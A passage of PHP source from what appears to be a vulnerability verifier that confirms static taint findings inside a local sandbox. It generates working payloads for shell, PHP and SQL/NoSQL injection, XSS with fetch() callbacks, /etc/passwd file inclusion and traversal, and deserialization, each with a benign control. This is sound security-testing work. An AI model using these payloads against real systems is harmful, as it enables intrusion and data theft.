        [$effectObserved] = $this->observeEffect($family, $canary, $callbackLog, $nonce, $input, $response);

        return [$response, $sinkReached, $effectObserved, $sinkReached && !$effectObserved];
    }

    /**
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function evidencePath(
        string $family,
        string $callbackLog,
        string $containerCanary,
        array $input,
    ): string {
        if ($family === 'server-side-request-forgery' || $family === 'cross-site-scripting') {
            return '/proof/' . basename($callbackLog);
        }
        return $family === 'path-traversal' && self::isDirectoryRead($input)
            ? $containerCanary . '.listing-proof'
            : $containerCanary;
    }

    /**
     * The attacks in the order they are tried, each with the request that replays it with a visible effect (if
     * any) and the benign control that takes the same form.
     *
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     */
    private function payloads(
        array $finding,
        array $input,
        string $nonce,
        string $canary,
        string $controlCanary,
        string $proofDirectory,
        string $containerProofDirectory,
        string $callbackBaseUrl,
        string $stackControlUrl,
        string $callableName,
    ): array {
        $family = is_string($finding['family'] ?? null) ? $finding['family'] : '';
        $issueType = is_string($finding['issue_type'] ?? null) ? $finding['issue_type'] : '';
        $key = is_string($input['key'] ?? null) ? $input['key'] : '';
        $controlUrl = is_string($input['control_url'] ?? null)
            ? $input['control_url']
            : $stackControlUrl;
        $attempts = match ($family) {
            'os-command-execution' => self::shellPayloads($input, $key, $canary),
            'local-file-inclusion' => $this->includePayloads(
                $input,
                $key,
                $nonce,
                $canary,
                $proofDirectory,
                $containerProofDirectory,
            ),
            'php-code-injection' => self::evalPayloads($input, $key, $nonce, $canary),
            'path-traversal' => self::pathPayloads($input, $key, $canary, $controlCanary),
            'sql-injection' => self::sqlPayloads($input, $key, $nonce),
            'nosql-injection' => self::nosqlPayloads($key, $nonce),
            'cross-site-scripting' => self::xssAttempts(
                $issueType,
                $key,
                $callbackBaseUrl,
                $nonce,
            ),
            'unsafe-deserialization' => self::unserializePayloads($input, $key, $nonce),
            default => self::singleAttempts(
                $family,
                $input,
                $key,
                $nonce,
                $callbackBaseUrl,
                $controlUrl,
                $callableName,
            ),
        };
        // Without an effect, the last attempt's control decides whether the benign request still works. When
        // checking a fix, that is the form that reproduced the finding on the original code.
        $reproduced = is_int($input['reproduced_attempt'] ?? null) ? $input['reproduced_attempt'] : null;
        if ($reproduced !== null && isset($attempts[$reproduced])) {
            $last = $attempts[$reproduced];
            unset($attempts[$reproduced]);
            $attempts = [...$attempts, $last];
        }
        /** @var array<string, string> $companions */
        $companions = is_array($input['companion_parameters'] ?? null) ? $input['companion_parameters'] : [];

        return array_map(
            static fn(array $attempt): array => [
                'attack' => $attempt['attack'] + $companions,
                'replay' => $attempt['replay'] === null ? null : $attempt['replay'] + $companions,
                'control' => $attempt['control'] + $companions,
            ],
            $attempts,
        );
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function shellPayloads(array $input, string $key, string $canary): array
    {
        $forms = ['hello;%s;#', 'hello|%s', 'hello||%s', "hello\n%s", 'hello&%s', '$(%s)', '`%s`'];
        $attempts = [];
        foreach ($forms as $index => $form) {
            $write = $index === 0 ? 'id > ' . self::shellQuote($canary) : 'id>' . $canary;
            $attempts[] = [
                'attack' => [$key => self::encodeInput($input, str_replace('%s', $write, $form))],
                'replay' => [$key => self::encodeInput($input, str_replace('%s', 'id', $form))],
                'control' => [$key => self::encodeInput($input, 'hello')],
            ];
        }
        return $attempts;
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function evalPayloads(array $input, string $key, string $nonce, string $canary): array
    {
        $statement = 'file_put_contents(' . self::phpString($canary) . ', ' . self::phpString($nonce) . ');';
        $attempts = [];
        $payloads = [$statement, "';" . $statement . '//', '";' . $statement . '//', ');' . $statement . '//'];
        foreach ($payloads as $payload) {
            $attempts[] = [
                'attack' => [$key => self::encodeInput($input, $payload)],
                'replay' => null,
                'control' => [$key => self::encodeInput($input, '1 + 1')],
            ];
        }
        return $attempts;
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function pathPayloads(array $input, string $key, string $canary, string $controlCanary): array
    {
        $globSuffix = strtolower((string) ($input['sink_api'] ?? '')) === 'glob' ? '/*' : '';
        return [[
            'attack' => [$key => self::encodeInput($input, $canary . $globSuffix)],
            'replay' => self::fileOperation($input) === 'read'
                ? [$key => self::encodeInput($input, '/etc/passwd')]
                : null,
            'control' => [$key => self::encodeInput($input, $controlCanary . $globSuffix)],
        ]];
    }

    /**
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function nosqlPayloads(string $key, string $nonce): array
    {
        return [[
            'attack' => [$key . '[$ne]' => 'psalm-online-absent-' . $nonce],
            'replay' => null,
            'control' => [$key => 'psalm-online-absent-' . $nonce],
        ]];
    }

    /**
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function xssAttempts(
        string $issueType,
        string $key,
        string $callbackBaseUrl,
        string $nonce,
    ): array {
        $callback = $callbackBaseUrl . '/xss-' . $nonce;
        $javascript = "fetch('" . $callback . "')";
        $element = '<img src=x onerror="' . $javascript . '">';
        $payloads = match ($issueType) {
            'TaintedHtmlAttribute' => [
                'x onerror=' . $javascript,
                'x" autofocus onfocus="' . $javascript . '" x="',
                "x' autofocus onfocus='" . $javascript . "' x='",
            ],
            'TaintedUrlScheme' => ['javascript:' . $javascript],
            default => [
                $element,
                '">' . $element,
                "'>" . $element,
                '</textarea>' . $element,
            ],
        };
        $control = $issueType === 'TaintedUrlScheme' ? '/psalm-online-safe' : 'psalm-online-safe';

        $attempts = [];
        foreach ($payloads as $index => $payload) {
            $attemptCallback = $callback . '-' . $index;
            $attempts[] = [
                'attack' => [$key => str_replace($callback, $attemptCallback, $payload)],
                'replay' => null,
                'control' => [$key => $control],
            ];
        }
        return $attempts;
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function unserializePayloads(array $input, string $key, string $nonce): array
    {
        $property = 'psalm_online';
        $serialized = 'O:8:"stdClass":1:{s:' . strlen($property) . ':"' . $property . '";s:'
            . strlen($nonce) . ':"' . $nonce . '";}';
        $objectClass = 'PsalmOnlineObject_' . $nonce;
        $callbackSerialized = 'O:' . strlen($objectClass) . ':"' . $objectClass . '":0:{}';
        $controlValue = 'psalm-online-control';
        $control = [$key => self::encodeInput(
            $input,
            's:' . strlen($controlValue) . ':"' . $controlValue . '";',
        )];
        return [
            [
                'attack' => [$key => self::encodeInput($input, $serialized)],
                'replay' => null,
                'control' => $control,
            ],
            [
                'attack' => [$key => self::encodeInput($input, $callbackSerialized)],
                'replay' => null,
                'control' => $control,
            ],
        ];
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function singleAttempts(
        string $family,
        array $input,
        string $key,
        string $nonce,
        string $callbackBaseUrl,
        string $controlUrl,
        string $callableName,
    ): array {
        [$attack, $control] = self::singlePayload(
            $family,
            $input,
            $key,
            $nonce,
            $callbackBaseUrl,
            $controlUrl,
            $callableName,
        );
        return [['attack' => $attack, 'replay' => null, 'control' => $control]];
    }

    /**
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     * @psalm-pure
     */
    private static function sqlPayloads(array $input, string $key, string $nonce): array
    {
        $marker = substr($nonce, 0, 12);
        $pairs = [
            ["' OR 'psalm{$marker}'='psalm{$marker}' -- ", "' AND 'psalm{$marker}'='different' -- "],
            ['0 OR 1=1', '0 AND 1=0'],
            ['0) OR 1=1 -- ', '0) AND 1=0 -- '],
            ["\" OR \"psalm{$marker}\"=\"psalm{$marker}\" -- ", "\" AND \"psalm{$marker}\"=\"different\" -- "],
        ];

        return array_map(
            static fn(array $pair): array => [
                'attack' => [$key => self::encodeInput($input, $pair[0])],
                'replay' => null,
                'control' => [$key => self::encodeInput($input, $pair[1])],
            ],
            $pairs,
        );
    }

    /** @psalm-pure */
    private static function isDifferentialFamily(string $family): bool
    {
        return $family === 'sql-injection' || $family === 'nosql-injection';
    }

    /**
     * @param array<string, mixed> $input
     * @return 'read'|'write'|'delete'
     * @psalm-pure
     */
    private static function fileOperation(array $input): string
    {
        $api = is_string($input['sink_api'] ?? null) ? strtolower($input['sink_api']) : '';
        if ($api === 'unlink' || $api === 'rmdir') {
            return 'delete';
        }
        if (str_contains($api, 'put_contents')
            || str_contains($api, 'mkdir')
            || str_contains($api, 'touch')
            || str_contains($api, 'rename')
            || str_contains($api, 'move_uploaded_file')
            || str_contains($api, 'symlink')
            || str_contains($api, 'link')
        ) {
            return 'write';
        }

        return 'read';
    }

    /**
     * @param array<string, mixed> $input
     * @return array{array<string, string>, array<string, string>}
     * @psalm-pure
     */
    private static function singlePayload(
        string $family,
        array $input,
        string $key,
        string $nonce,
        string $callbackBaseUrl,
        string $controlUrl,
        string $callableName,
    ): array {
        $controlCallable = is_string($input['control_callable'] ?? null)
            ? $input['control_callable']
            : 'strlen';
        return match ($family) {
            'code-execution' => [
                [
                    $key => self::encodeInput($input, $callableName),
                    'argument' => 'psalm-online',
                ],
                [$key => self::encodeInput($input, $controlCallable), 'argument' => 'hello'],
            ],
            'server-side-request-forgery' => [
                    [$key => self::encodeInput(
                        $input,
                        $callbackBaseUrl . '/' . $nonce . self::urlSuffix($input),
                    )],
                    [$key => self::encodeInput(
                        $input,
                        $controlUrl . self::urlSuffix($input),
                    )],
                ],
            default => throw new RuntimeException('Unsupported verification family: ' . $family),
        };
    }

    /**
     * The payload file by absolute path and as a `file://` URL, which also passes checks that look for "file". Each
     * replay includes `/etc/passwd` the same way, unless the sink appends a suffix.
     *
     * @param array<string, mixed> $input
     * @return non-empty-list<Attempt>
     */
    private function includePayloads(
        array $input,
        string $key,
        string $nonce,
        string $canary,
        string $proofDirectory,
        string $containerProofDirectory,
    ): array {
        $payloadName = 'include-' . $nonce . '.php';
        $payload = $proofDirectory . DIRECTORY_SEPARATOR . $payloadName;
        $code = '<?php file_put_contents(' . self::phpString($canary) . ', '
            . self::phpString($nonce) . '); echo ' . self::phpString($nonce) . ';';
        if (file_put_contents($payload, $code) === false) {
            throw new RuntimeException('Could not create the local-file-inclusion payload');
        }

        $suffix = is_string($input['sink_suffix'] ?? null) ? $input['sink_suffix'] : '';
        $containerPayload = $containerProofDirectory . '/' . $payloadName;
        $attack = $suffix !== '' && str_ends_with($containerPayload, $suffix)
            ? substr($containerPayload, 0, -strlen($suffix))
            : $containerPayload;
        $controlFile = 'home.php';
        $control = $suffix !== '' && substr($controlFile, -strlen($suffix)) === $suffix
            ? substr($controlFile, 0, -strlen($suffix))
            : $controlFile;

        $replay = static fn(string $path): ?array => $suffix === ''
            ? [$key => self::encodeInput($input, $path)]
            : null;

        return [
            [
                'attack' => [$key => self::encodeInput($input, $attack)],
                'replay' => $replay('/etc/passwd'),
                'control' => [$key => self::encodeInput($input, $control)],
            ],
            [
                'attack' => [$key => self::encodeInput($input, 'file://' . $attack)],
                'replay' => $replay('file:///etc/passwd'),
                // An absolute file:// URL for a file that exists and is harmless to include.
                'control' => [$key => self::encodeInput($input, 'file:///dev/null')],
            ],
        ];
    }

    /**
     * @param array<string, string> $parameters
     * @param array<string, mixed> $input
     */
    private function request(
        int $port,
        string $method,
        string $path,
        array $parameters,
        array $input,
        ?float $timeout = null,
    ): string {
        $encoded = http_build_query($parameters, '', '&', PHP_QUERY_RFC3986);
        $body = $method === 'POST' ? $encoded : '';
        $target = $path . ($method === 'GET' && $encoded !== '' ? '?' . $encoded : '');
        $request = $method . ' ' . $target . " HTTP/1.0\r\n"
            . 'Host: 127.0.0.1:' . $port . "\r\n"
            . "Connection: close\r\n";
        $cookies = [];
        /** @var mixed $cookie */
        foreach (is_array($input['required_cookies'] ?? null) ? $input['required_cookies'] : [] as $cookie) {
            if (is_string($cookie) && $cookie !== '') {
                $cookies[$cookie] = 'psalm-online';
            }
        }
        /** @var mixed $authenticatedCookies */
        $authenticatedCookies = $input['authenticated_cookies'] ?? null;
        if (is_array($authenticatedCookies)) {
            /** @var mixed $value */
            foreach ($authenticatedCookies as $cookie => $value) {
                if (is_string($cookie) && $cookie !== '' && is_string($value)) {
                    $cookies[$cookie] = $value;
                }
            }
        }
        if ($cookies !== []) {
            $request .= 'Cookie: ' . implode('; ', array_map(
                static fn(string $cookie, string $value): string => $cookie . '=' . $value,
                array_keys($cookies),
                $cookies,
            )) . "\r\n";
        }
        if ($method === 'POST') {
            $request .= "Content-Type: application/x-www-form-urlencoded\r\n"
                . 'Content-Length: ' . strlen($body) . "\r\n";
        }
        $request .= "\r\n" . $body;

        return HttpProbe::exchange(
            '127.0.0.1:' . $port,
            $request,
            $timeout ?? (float) $this->timeout,
            $this->runCancellation,
        );
    }

    /**
     * Build a copy-pasteable equivalent of the exact HTTP request sent by the verifier.
     * The command contains only verifier-generated payloads and the locally allocated port;
     * application output and credentials are deliberately excluded.
     *
     * @param array<string, string> $parameters
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function reproductionCommand(
        int $port,
        string $method,
        string $path,
        array $parameters,
        array $input,
        int $timeout,
        bool $defineHost = true,
    ): string {
        $url = 'http://${TARGET_HOST}:' . $port . $path;
        $parts = $defineHost ? ['TARGET_HOST="${TARGET_HOST:-127.0.0.1}";'] : [];
        $authentication = is_array($input['authentication'] ?? null) ? $input['authentication'] : null;
        if ($authentication !== null
            && is_string($authentication['path'] ?? null)
            && is_string($authentication['credential_field'] ?? null)
        ) {
            $parts[] = 'if [ -z "${PSALM_ONLINE_COOKIE_JAR:-}" ]; then';
            $parts[] = 'PSALM_ONLINE_COOKIE_JAR="$(mktemp)";';
            $parts[] = 'trap \'rm -f "$PSALM_ONLINE_COOKIE_JAR"\' EXIT; fi;';
            $parts[] = 'curl -sS --globoff --max-time ' . $timeout
                . ' --request POST --cookie-jar "$PSALM_ONLINE_COOKIE_JAR" --output /dev/null'
                . ' --header ' . self::shellQuote('Content-Type: application/x-www-form-urlencoded')
                . ' --data-urlencode "' . $authentication['credential_field']
                . '=${PSALM_ONLINE_AUTH_VALUE:?set PSALM_ONLINE_AUTH_VALUE to the credential committed in '
                . 'the endpoint}"'
                . ' --url "http://${TARGET_HOST}:' . $port . $authentication['path'] . '";';
        }
        $parts[] = 'curl -sS --globoff --max-time ' . $timeout;
        $parts[] = '--request ' . $method;
        $parts[] = '--include';
        $parts[] = '--url "' . $url . '"';
        if ($authentication !== null) {
            $parts[] = '--cookie "$PSALM_ONLINE_COOKIE_JAR"';
        }
        $cookies = is_array($input['required_cookies'] ?? null) ? $input['required_cookies'] : [];
        if ($cookies !== []) {
            $parts[] = '--header ' . self::shellQuote('Cookie: ' . implode('; ', array_map(
                static fn(mixed $cookie): string => (string) $cookie . '=psalm-online',
                $cookies,
            )));
        }
        if ($method === 'POST') {
            $parts[] = '--header ' . self::shellQuote('Content-Type: application/x-www-form-urlencoded');
        } else {
            $parts[] = '--get';
        }
        foreach ($parameters as $key => $value) {
            // curl performs the same RFC3986 form encoding as the verifier, but leaving the
            // value readable here makes the injected command/URL/path auditable in the PoC.
            $parts[] = '--data-urlencode ' . self::shellDoubleQuote($key . '=' . $value);
        }

        return implode(" \\\n  ", $parts);
    }

    /**
     * @param array<string, string> $parameters
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function browserReproductionCommand(
        int $port,
        string $method,
        string $path,
        array $parameters,
        array $input,
    ): string {
        if ($method === 'GET') {
            $query = http_build_query($parameters, '', '&', PHP_QUERY_RFC3986);
            $target = $path . ($query === '' ? '' : (str_contains($path, '?') ? '&' : '?') . $query);
            return '# Open in a browser and observe the nonce-bound callback' . "\n"
                . 'http://${TARGET_HOST:-127.0.0.1}:' . $port . $target;
        }

        return '# Submit this exact form request in a browser and observe the nonce-bound callback' . "\n"
            . self::reproductionCommand($port, $method, $path, $parameters, $input, 30);
    }

    /**
     * Show the exact bounded HTTP response separately from the raw sandbox oracle.  The labels
     * make it explicit which bytes came from the application and which were read by the verifier
     * from the nonce-bound artifact; neither is rewritten into a synthetic application response.
     *
     * @param array{parameters: array<string, string>, evidence: ?string, response: string}|null $reflection
     * @psalm-pure
     */
    private static function proofTranscript(
        string $family,
        string $file,
        mixed $line,
        string $response,
        bool $sinkReached,
        bool $effectObserved,
        bool $controlPassed,
        bool $controlEffectObserved,
        ?string $effectDetail,
        string $evidencePath,
        ?array $reflection,
    ): string {
        $location = $file . (is_int($line) ? ':' . $line : '');
        $lines = [
            str_ends_with($evidencePath, '.listing-proof')
                ? '=== Verifier-captured directory listing ==='
                : '=== Raw sandbox evidence ===',
            '$ cat ' . self::shellQuote($evidencePath),
        ];
        if ($effectObserved && $effectDetail !== null) {
            $lines[] = $effectDetail;
        } else {
            $lines[] = '[artifact absent]';
        }
        $lines[] = '';
        $lines[] = '=== Verification facts ===';
        $lines[] = 'instrumented sink ' . $location . ': ' . ($sinkReached ? 'reached' : 'not reached');
        $lines[] = 'attack artifact: ' . ($effectObserved ? 'observed' : 'absent');
        $lines[] = 'benign control reached same sink: ' . ($controlPassed ? 'yes' : 'no');
        $lines[] = 'benign control produced attack artifact: ' . ($controlEffectObserved ? 'yes' : 'no');
        if ($reflection !== null) {
            $lines[] = 'reflection response shows the effect, benign control response does not: '
                . ($reflection['evidence'] !== null ? 'yes' : 'no');
        }
        $lines[] = '';
        $lines[] = '=== Raw HTTP response (bounded to ' . self::MAX_RAW_RESPONSE_BYTES . ' bytes) ===';
        $lines[] = self::boundedResponse($response, null);
        if ($reflection !== null && $reflection['evidence'] !== null) {
            $lines[] = '';
            $lines[] = '=== Raw HTTP response to the reflection request (bounded to '
                . self::MAX_RAW_RESPONSE_BYTES . ' bytes) ===';
            $lines[] = self::boundedResponse($reflection['response'], $reflection['evidence']);
        }

        return implode("\n", $lines);
    }

    /**
     * The response, or its first bytes if it is longer than the bound. When the evidence lies past them, the
     * headers and the lines around the evidence instead, with the omissions marked.
     *
     * @psalm-pure
     */
    private static function boundedResponse(string $response, ?string $evidence): string
    {
        if (strlen($response) <= self::MAX_RAW_RESPONSE_BYTES) {
            return rtrim($response);
        }
        $offset = $evidence === null ? false : strpos($response, $evidence);
        $headerEnd = strpos($response, "\r\n\r\n");
        if ($evidence === null || $offset === false || $headerEnd === false
            || $offset + strlen($evidence) <= self::MAX_RAW_RESPONSE_BYTES
        ) {
            return rtrim(substr($response, 0, self::MAX_RAW_RESPONSE_BYTES)) . "\n[truncated]";
        }
        $headers = substr($response, 0, $headerEnd);
        $start = max($headerEnd + 4, $offset - intdiv(self::MAX_RAW_RESPONSE_BYTES, 4));
        $lineStart = strrpos(substr($response, 0, $start), "\n");
        $start = $lineStart === false ? $start : $lineStart + 1;

        return $headers . "\n\n[...]\n"
            . rtrim(substr($response, $start, self::MAX_RAW_RESPONSE_BYTES - strlen($headers))) . "\n[truncated]";
    }

    /**
     * @param array<string, mixed> $finding
     * @return array{file: string, code: string}
     */
    private static function instrumentSink(
        array $finding,
        string $root,
        string $marker,
        string $nonce,
        string $callableName,
        string $canary,
    ): array {
        $relative = $finding['file'] ?? null;
        $line = $finding['line'] ?? null;
        $issueType = $finding['issue_type'] ?? null;
        if (!is_string($relative) || !is_int($line) || !is_string($issueType)) {
            throw new RuntimeException('Finding does not identify an instrumentable sink');
        }
        $rootPath = realpath($root);
        $file = realpath($root . DIRECTORY_SEPARATOR . $relative);
        if ($rootPath === false || $file === false || !str_starts_with($file, $rootPath . DIRECTORY_SEPARATOR)) {
            throw new RuntimeException('Finding sink escaped the repository checkout');
        }
        $code = file_get_contents($file);
        if (!is_string($code)) {
            throw new RuntimeException('Could not read the finding sink for instrumentation');
        }
        $lines = preg_split('/(?<=\n)/', $code);
        if (!is_array($lines)) {
            throw new RuntimeException('Could not read the finding sink for instrumentation');
        }
        $pattern = match ($issueType) {
            'TaintedShell' => '/\b(?:exec|system|shell_exec|passthru|popen|proc_open)\s*\(/i',
            'TaintedCallable' => '/(?:call_user_func(?:_array)?\s*\(|new\s+\$|->\s*\$[A-Za-z_])/i',
            'TaintedEval' => '/\b(?:eval|assert|create_function)\s*\(/i',
            'TaintedInclude' => '/\b(?:include|include_once|require|require_once)\b/i',
            'TaintedSSRF' => '/(?:curl_(?:init|setopt)|file_get_contents|fsockopen|stream_socket_client'
                . '|->(?:get|post|request|sendRequest))\s*\(/i',
            'TaintedFile' => '/\b(?:file_get_contents|file_put_contents|fopen|unlink|copy|file|link|mkdir'
                . '|move_uploaded_file|readfile|rename|rmdir|symlink|touch|glob|scandir|opendir'
                . '|highlight_file|show_source)\s*\(/i',
            'TaintedSql' => '/(?:\b(?:mysqli_query|mysqli_real_query|mysqli_multi_query|pg_exec|pg_query'
                . '|pg_send_query)\s*\(|->\s*(?:query|querySingle|exec|prepare|real_query|multi_query)\s*\()/i',
            'TaintedNosql' => '/(?:->\s*(?:find|findOne|aggregate|update|delete)|\b(?:find|query|aggregate))\s*\(/i',
            'TaintedHtml', 'TaintedHtmlAttribute', 'TaintedUrlScheme' => '/\b(?:echo|print)\b|<\?=/i',
            'TaintedUnserialize' => '/\b(?:unserialize|igbinary_unserialize)\s*\(/i',
            default => throw new RuntimeException('Unsupported sink instrumentation type: ' . $issueType),
        };
        $preferred = $line - 1;
        $index = null;
        $distance = null;
        $reportedSnippet = is_array($finding['static'] ?? null)
            && is_string($finding['static']['snippet'] ?? null)
            ? trim($finding['static']['snippet'])
            : '';
        foreach ($lines as $candidateIndex => $candidate) {
            if ($reportedSnippet !== '' && trim($candidate) === $reportedSnippet) {
                $index = $candidateIndex;
                break;
            }
            if (preg_match($pattern, $candidate) !== 1) {
                continue;
            }
            $candidateDistance = abs($candidateIndex - $preferred);
            if ($distance === null || $candidateDistance < $distance) {
                $index = $candidateIndex;
                $distance = $candidateDistance;
            }
        }
        if ($index === null || !isset($lines[$index])) {
            throw new RuntimeException('Could not locate the reported sink for runtime instrumentation');
        }
        $candidate = $lines[$index];
        $indent = substr($candidate, 0, strlen($candidate) - strlen(ltrim($candidate)));
        $insertIndex = $index;
        if ($issueType === 'TaintedNosql' && str_contains($candidate, 'function ')) {
            foreach (array_slice($lines, $index, 6, true) as $lineIndex => $functionLine) {
                if (!str_contains($functionLine, '{')) {
                    continue;
                }
                $insertIndex = $lineIndex + 1;
                $indent = substr($functionLine, 0, strlen($functionLine) - strlen(ltrim($functionLine))) . '    ';
                break;
            }
        }
        $statement = $indent . '\\file_put_contents(' . self::phpString($marker) . ', '
            . self::phpString($nonce . "\n") . ', FILE_APPEND);' . "\n";
        if ($issueType === 'TaintedCallable') {
            $statement = $indent . 'if (!\\function_exists(' . self::phpString($callableName) . ')) { function '
                . $callableName . '(...$_psalmOnlineIgnored): void { \\file_put_contents('
                . self::phpString($canary) . ', ' . self::phpString($nonce) . '); } }' . "\n"
                . $statement;
        } elseif ($issueType === 'TaintedUnserialize') {
            $statement = $indent . 'if (!\\function_exists(' . self::phpString($callableName) . ')) { function '
                . $callableName . '(string $_psalmOnlineClass): void { \\file_put_contents('
                . self::phpString($canary) . ', ' . self::phpString('object:')
                . ' . $_psalmOnlineClass); } }' . "\n"
                . $indent . '\\ini_set(' . self::phpString('unserialize_callback_func') . ', '
                . self::phpString($callableName) . ');' . "\n"
                . $statement;
        }
        $after = null;
        if ($issueType === 'TaintedUnserialize'
            && preg_match(
                '/^\s*(\$[A-Za-z_][A-Za-z0-9_]*)\s*=\s*(?:\\\\)?(?:igbinary_)?unserialize\s*\(/i',
                $candidate,
                $assignment,
            ) === 1
            && isset($assignment[1])
        ) {
            $value = $assignment[1];
            $after = $indent . '\\file_put_contents(' . self::phpString($canary) . ', \\is_object(' . $value
                . ') ? ' . self::phpString('object:') . ' . \\get_class(' . $value . ') : \\gettype(' . $value
                . '));' . "\n";
        }
        if (self::startsInHtml($code, strlen(implode('', array_slice($lines, 0, $insertIndex))))) {
            // The closing tag swallows the newline after it, so the page prints nothing extra.
            $statement = '<?php ' . ltrim($statement, " \t") . '?>' . "\n";
        }
        array_splice($lines, $insertIndex, 0, [$statement]);
        if ($after !== null) {
            array_splice($lines, $insertIndex + 2, 0, [$after]);
        }
        if (file_put_contents($file, implode('', $lines)) === false) {
            throw new RuntimeException('Could not instrument the reported sink');
        }

        return ['file' => $file, 'code' => $code];
    }

    /**
     * Whether the byte at the offset is outside PHP tags, like the markup of `<p><?php include($page); ?></p>`.
     *
     * @psalm-pure
     */
    private static function startsInHtml(string $code, int $offset): bool
    {
        $position = 0;
        foreach (token_get_all($code) as $token) {
            $text = is_array($token) ? $token[1] : $token;
            $position += strlen($text);
            if ($position > $offset) {
                return is_array($token)
                    && ($token[0] === T_INLINE_HTML || $token[0] === T_OPEN_TAG || $token[0] === T_OPEN_TAG_WITH_ECHO);
            }
        }

        return false;
    }

    private static function unlinkIfExists(string $file): void
    {
        if (file_exists($file)) {
            unlink($file);
        }
    }

    /** @param array<string, mixed> $input */
    private function prepareOracle(
        string $family,
        array $input,
        string $canary,
        string $controlCanary,
        string $nonce,
    ): void {
        self::removeOraclePath($canary);
        self::removeOraclePath($controlCanary);
        if ($family !== 'path-traversal') {
            return;
        }

        $operation = self::fileOperation($input);
        if ($operation === 'read' && self::isDirectoryRead($input)) {
            self::prepareDirectoryOracle($canary, self::pathReadMarker($nonce));
            return;
        }
        $contents = $operation === 'read' ? self::pathReadMarker($nonce) : $nonce;
        if (($operation === 'read' || $operation === 'delete')
            && file_put_contents($canary, $contents) === false
        ) {
            throw new RuntimeException('Could not create the filesystem attack oracle');
        }
        if ($operation === 'delete'
            && file_put_contents($controlCanary, 'psalm-online-benign') === false
        ) {
            throw new RuntimeException('Could not create the filesystem control oracle');
        }
    }

    /** @psalm-pure */
    private static function pathReadMarker(string $nonce): string
    {
        return hash('sha256', 'psalm-online-path-read:' . $nonce);
    }

    /**
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function isDirectoryRead(array $input): bool
    {
        $api = is_string($input['sink_api'] ?? null) ? strtolower($input['sink_api']) : '';
        return $api === 'scandir' || $api === 'opendir' || $api === 'glob';
    }

    private static function prepareDirectoryOracle(string $directory, string $entry): void
    {
        if (!mkdir($directory, 0777) || file_put_contents($directory . DIRECTORY_SEPARATOR . $entry, '') === false) {
            throw new RuntimeException('Could not create the filesystem directory oracle');
        }
    }

    private static function removeOraclePath(string $path): void
    {
        if (is_dir($path) && !is_link($path)) {
            RepositoryManager::remove($path);
            return;
        }
        self::unlinkIfExists($path);
    }

    /** @param array<string, mixed> $input */
    private function prepareControlOracle(
        string $family,
        array $input,
        string $canary,
        string $controlCanary,
        string $nonce,
    ): void {
        if ($family !== 'path-traversal') {
            self::removeOraclePath($canary);
            self::removeOraclePath($controlCanary);
            return;
        }

        self::removeOraclePath($canary);
        self::removeOraclePath($controlCanary);
        $operation = self::fileOperation($input);
        if ($operation === 'read') {
            if (self::isDirectoryRead($input)) {
                self::prepareDirectoryOracle($controlCanary, 'psalm-online-benign');
                return;
            }
            if (file_put_contents($controlCanary, 'psalm-online-benign') === false) {
                throw new RuntimeException('Could not create the filesystem read control');
            }
            return;
        }
        if ($operation === 'delete') {
            if (file_put_contents($canary, $nonce) === false
                || file_put_contents($controlCanary, 'psalm-online-benign') === false
            ) {
                throw new RuntimeException('Could not reset the filesystem deletion control');
            }
        }
    }

    /**
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function encodeInput(array $input, string $value): string
    {
        return ($input['encoding'] ?? 'identity') === 'base64-reverse'
            ? base64_encode(strrev($value))
            : $value;
    }

    /**
     * @param array<string, mixed> $input
     * @psalm-pure
     */
    private static function urlSuffix(array $input): string
    {
        return is_string($input['required_url_suffix'] ?? null) ? $input['required_url_suffix'] : '';
    }

    private function awaitServer(int $port): void
    {
        $deadline = microtime(true) + (float) $this->timeout;
        do {
            try {
                $socket = connect('127.0.0.1:' . $port, cancellation: $this->requestCancellation(1));
                $socket->close();
                return;
            } catch (CancelledException $e) {
                self::rethrowRunCancellation($e);
            } catch (ConnectException) {
            }
            $this->delayForRetry(0.05);
        } while (microtime(true) < $deadline);

        throw new RuntimeException('PHP verification server did not start on port ' . $port);
    }

    private function requestCancellation(float $timeout): Cancellation
    {
        $timeoutCancellation = new TimeoutCancellation($timeout);
        return $this->runCancellation === null
            ? $timeoutCancellation
            : new CompositeCancellation($timeoutCancellation, $this->runCancellation);
    }

    private function delayForRetry(float $seconds): void
    {
        try {
            delay($seconds, cancellation: $this->runCancellation);
        } catch (CancelledException $e) {
            self::rethrowRunCancellation($e);
            throw $e;
        }
    }

    /** @psalm-pure */
    private static function rethrowRunCancellation(CancelledException $e): void
    {
        $previous = $e->getPrevious();
        if ($previous instanceof RunDeadlineReached || $previous instanceof RunInterrupted) {
            throw $previous;
        }
    }

    private function awaitFile(string $path): bool
    {
        $deadline = microtime(true) + 1.0;
        do {
            if (file_exists($path)) {
                return true;
            }
            delay(0.025);
        } while (microtime(true) < $deadline);
        return false;
    }

    private function awaitContent(string $path, string $needle): bool
    {
        $deadline = microtime(true) + 1.0;
        do {
            if (file_exists($path)) {
                $content = file_get_contents($path);
                if (is_string($content) && str_contains($content, $needle)) {
                    return true;
                }
            }
            delay(0.025);
        } while (microtime(true) < $deadline);
        return false;
    }

    private function awaitCommandIdentity(string $path): ?string
    {
        $deadline = microtime(true) + 1.0;
        do {
            if (file_exists($path)) {
                $content = file_get_contents($path);
                if (is_string($content)) {
                    $identity = trim($content);
                    if (strlen($identity) <= 1_000
                        && preg_match(
                            '/^uid=\d+(?:\([^\r\n)]*\))?\s+gid=\d+(?:\([^\r\n)]*\))?(?:\s+groups=.*)?$/',
                            $identity,
                        ) === 1
                    ) {
                        return $identity;
                    }
                }
            }
            delay(0.025);
        } while (microtime(true) < $deadline);
        return null;
    }

